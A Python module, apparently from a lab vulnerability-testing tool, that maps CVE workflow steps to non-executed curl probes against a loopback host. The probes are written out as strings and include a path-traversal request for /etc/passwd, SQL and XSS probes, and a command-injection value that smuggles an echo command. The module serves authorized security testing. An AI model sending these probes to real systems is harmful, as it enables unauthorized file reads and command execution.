"""Non-executing PoC drafts derived from a workflow.

The draft is a review aid for the isolated local lab: it turns workflow steps
into concrete verification probes with expected observations. It is never
executed, it only addresses loopback hosts, and it deliberately contains no
weaponized payloads (no shells, persistence, or destructive actions).
"""

from __future__ import annotations

from typing import Any

from vuln2action.domain import Workflow

LAB_BASE_URL = "http://127.0.0.1:8080"
SAFETY = (
    "Reference-only PoC draft: NOT executed, lab-local (loopback) only, "
    "authorized isolated lab use."
)
NOT_CLAIMED = (
    "This draft does not establish exploitability, code execution, or data modification.",
    "A probe is only meaningful when a separately authorized lab run records its output.",
)


def _traversal_probe() -> dict[str, str]:
    return {
        "command": (
            f'curl --path-as-is -sS -i "{LAB_BASE_URL}/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"'
        ),
        "expected_observation": (
            "HTTP 200 with a passwd-style file body means traversal is reachable; "
            "404/403 means it is not."
        ),
        "risk": "READ_ONLY",
    }


def _sql_probe() -> dict[str, str]:
    return {
        "command": f'curl -sS -i "{LAB_BASE_URL}/?id=%27"',
        "expected_observation": (
            "A SQL error signature indicates input reaches the query; it does not prove data extraction."
        ),
        "risk": "READ_ONLY",
    }


def _xss_probe() -> dict[str, str]:
    return {
        "command": f'curl -sS -i "{LAB_BASE_URL}/?q=%3Cscript%3EV2A_XSS_PROBE%3C%2Fscript%3E"',
        "expected_observation": (
            "The harmless V2A_XSS_PROBE marker reflected without encoding indicates candidate XSS; "
            "no script is executed by this draft."
        ),
        "risk": "READ_ONLY",
    }


def _command_probe() -> dict[str, str]:
    return {
        "command": f'curl -sS -i "{LAB_BASE_URL}/?id=1%3B%20echo%20V2A_CMD_PROBE"',
        "expected_observation": (
            "The benign V2A_CMD_PROBE marker in the body indicates the parameter reached a shell; "
            "no destructive command is included."
        ),
        "risk": "READ_ONLY",
    }


def _auth_probe() -> dict[str, str]:
    return {
        "command": f'curl -sS -i "{LAB_BASE_URL}/admin"',
        "expected_observation": (
            "Compare the status without credentials against the baseline; 401/403 is expected, "
            "while other responses require manual review."
        ),
        "risk": "READ_ONLY",
    }


def _probe(action: str, detail: str, cve_description: str) -> dict[str, str]:
    text = f"{action} {detail}".lower()
    context = f"{text} {cve_description.lower()}"
    if "traversal" in text or "path" in text and "read" in text:
        return _traversal_probe()
    if "fingerprint" in text or "banner" in text or "version" in text:
        return {
            "command": f'curl -sS -I "{LAB_BASE_URL}/"',
            "expected_observation": "Record the Server header/version; it should match the lab image.",
            "risk": "READ_ONLY",
        }
    if "sql" in text:
        return _sql_probe()
    if "traversal" in context or "path normalization" in context:
        return _traversal_probe()
    if "sql injection" in context or "sqli" in context:
        return _sql_probe()
    if "cross-site scripting" in context or "cross site scripting" in context or "xss" in context:
        return _xss_probe()
    if any(
        term in context
        for term in (
            "command injection",
            "os command",
            "execute arbitrary command",
            "execute arbitrary code",
            "execute code",
            "remote code execution",
            "code execution",
        )
    ):
        return _command_probe()
    if any(term in context for term in ("unauthenticated", "authentication bypass", "auth bypass")):
        return _auth_probe()
    return {
        "command": f'curl -sS -i "{LAB_BASE_URL}/"',
        "expected_observation": "Baseline response used to confirm the service is reachable.",
        "risk": "READ_ONLY",
    }


def build_poc_draft(
    workflow: Workflow, lab_id: str | None = None, cve_description: str = ""
) -> dict[str, Any]:
    """Build a labelled, non-executed PoC draft from workflow steps."""
    steps = []
    for number, step in enumerate(workflow.steps, 1):
        probe = _probe(step.action, step.detail, cve_description)
        steps.append(
            {
                "number": number,
                "step_id": step.id,
                "action": step.action,
                "detail": step.detail,
                "command": probe["command"],
                "expected_observation": probe["expected_observation"],
                "risk": probe["risk"],
                "executed": False,
            }
        )
    return {
        "cve_id": workflow.cve_id,
        "lab_id": lab_id or getattr(workflow, "lab_id", None),
        "title": f"PoC draft for {workflow.cve_id}",
        "execution_status": "NOT_EXECUTED",
        "safety": SAFETY,
        "lab_base_url": LAB_BASE_URL,
        "assumptions": (
            "The lab service is reachable at 127.0.0.1 only.",
            "The operator is authorized to test the isolated local lab.",
        ),
        "steps": steps,
        "not_claimed": list(NOT_CLAIMED),
    }
